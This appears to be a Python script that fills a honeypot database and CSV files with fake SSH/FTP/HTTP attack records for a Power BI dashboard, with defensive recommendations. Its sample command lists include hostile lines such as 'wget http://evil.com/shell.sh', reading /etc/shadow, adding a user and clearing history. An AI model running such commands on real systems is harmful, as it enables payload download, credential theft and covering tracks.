"""
generate_sample_data.py
Run this ONCE before opening Power BI.
Creates honeypot.db + all 3 CSVs with 500 realistic fake attack records.
"""
import sqlite3, csv, random, uuid
from datetime import datetime, timedelta

DB = "honeypot.db"

FAKE_IPS = [
    "203.0.113.42", "198.51.100.7", "45.33.32.156",
    "103.21.244.0",  "185.220.101.5","77.83.142.33",
    "91.108.4.10",   "194.165.16.11","162.247.74.7",
    "5.188.62.55",   "171.25.193.25","199.87.154.255",
]
USERS     = ["root","admin","user","test","oracle",
             "ubuntu","pi","guest","administrator","postgres","deploy"]
PASSWORDS = ["123456","password","admin","root","toor",
             "qwerty","letmein","1234","pass","P@ssw0rd","changeme"]
SERVICES  = ["SSH","FTP","HTTP"]
CMDS_SSH  = [
    ["whoami","id","uname -a","cat /etc/passwd"],
    ["ls","ls -la","cat /etc/shadow","history"],
    ["ps aux","netstat","ifconfig","wget http://evil.com/shell.sh"],
    ["whoami","useradd -m hacker","crontab -e","history -c"],
    ["ls","pwd","cat /etc/os-release"],
]
ATTACK_TYPES = ["Privilege Escalation","Credential Access",
                "Malware / Download","Persistence","Reconnaissance",
                "Data Exfiltration","Lateral Movement","Log Tampering"]
SEVERITIES   = ["HIGH","HIGH","HIGH","MEDIUM","LOW"]
DEFENSES     = {
    "Privilege Escalation": "Audit sudoers. Use least-privilege accounts.",
    "Credential Access":    "Set /etc/shadow chmod 000. Enable PAM lockout.",
    "Malware / Download":   "Block outbound port 80/443 for server processes.",
    "Persistence":          "Monitor /etc/cron*, new users, authorized_keys.",
    "Reconnaissance":       "Restrict /proc access with hidepid=2.",
    "Data Exfiltration":    "Enable DLP rules. Log all file transfers.",
    "Lateral Movement":     "Segment network. Disable SSH agent forwarding.",
    "Log Tampering":        "Use remote syslog. Set chattr +i on log files.",
}

# ── Init DB tables ──────────────────────────────────────────────────────────
conn = sqlite3.connect(DB)
conn.execute("""CREATE TABLE IF NOT EXISTS attacks (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    timestamp TEXT, ip TEXT, port INTEGER,
    service TEXT, username TEXT, password TEXT,
    commands TEXT, session_id TEXT)""")
conn.execute("""CREATE TABLE IF NOT EXISTS threat_intel (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    timestamp TEXT, ip TEXT, service TEXT,
    username TEXT, command TEXT, attack_type TEXT,
    severity TEXT, recommendation TEXT, blocked TEXT,
    score_impact INTEGER, session_id TEXT)""")
conn.execute("""CREATE TABLE IF NOT EXISTS blocked_ips (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    timestamp TEXT, ip TEXT UNIQUE,
    reason TEXT, rule_name TEXT, active INTEGER DEFAULT 1)""")
conn.commit()

start_time = datetime.now() - timedelta(days=7)
attacks_rows     = []
threat_rows      = []
blocked_ips_done = set()

for _ in range(500):
    ts      = start_time + timedelta(seconds=random.randint(0, 7*24*3600))
    ts_str  = ts.strftime("%Y-%m-%d %H:%M:%S")
    ip      = random.choice(FAKE_IPS)
    port    = random.randint(49152, 65535)
    svc     = random.choice(SERVICES)
    user    = random.choice(USERS)
    pwd     = random.choice(PASSWORDS)
    sid     = str(uuid.uuid4())[:8]
    cmds    = random.choice(CMDS_SSH)
    cmd_str = " | ".join(cmds)

    attacks_rows.append((ts_str, ip, port, svc, user, pwd, cmd_str, sid))

    atype    = random.choice(ATTACK_TYPES)
    sev      = random.choice(SEVERITIES)
    rec      = DEFENSES.get(atype, "Review server hardening guide.")
    blocked  = "Yes" if random.random() > 0.3 else "No"
    impact   = random.randint(5, 30)
    cmd_used = random.choice(cmds)

    threat_rows.append((ts_str, ip, svc, user, cmd_used,
                        atype, sev, rec, blocked, impact, sid))

    if blocked == "Yes" and ip not in blocked_ips_done:
        rule = f"HONEYPOT_BLOCK_{ip.replace('.', '-')}"
        conn.execute(
            "INSERT OR IGNORE INTO blocked_ips VALUES (NULL,?,?,?,?,1)",
            (ts_str, ip, f"Honeypot [{svc}] — {sev} threat", rule)
        )
        blocked_ips_done.add(ip)

attacks_rows.sort(key=lambda r: r[0])
threat_rows.sort(key=lambda r: r[0])

conn.executemany(
    "INSERT INTO attacks VALUES (NULL,?,?,?,?,?,?,?,?)", attacks_rows)
conn.executemany(
    "INSERT INTO threat_intel VALUES (NULL,?,?,?,?,?,?,?,?,?,?,?)", threat_rows)
conn.commit()
conn.close()

# ── Export all 3 CSVs ───────────────────────────────────────────────────────
def write_csv(path, headers, rows):
    with open(path, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(headers)
        w.writerows(rows)
    print(f"[CSV] {path} — {len(rows)} rows")

write_csv("intrusion_log.csv",
    ["timestamp","ip","port","service","username","password","commands","session_id"],
    attacks_rows)

write_csv("threat_intel.csv",
    ["timestamp","ip","service","username","command","attack_type",
     "severity","recommendation","blocked","score_impact","session_id"],
    threat_rows)

conn2 = sqlite3.connect(DB)
brows = conn2.execute(
    "SELECT timestamp,ip,reason,rule_name,active FROM blocked_ips"
).fetchall()
conn2.close()
write_csv("blocked_ips.csv",
    ["timestamp","ip","reason","rule_name","active"], brows)

print()
print(f"Done. honeypot.db created with {len(attacks_rows)} sample attacks.")
print("Load intrusion_log.csv, threat_intel.csv, blocked_ips.csv into Power BI.")
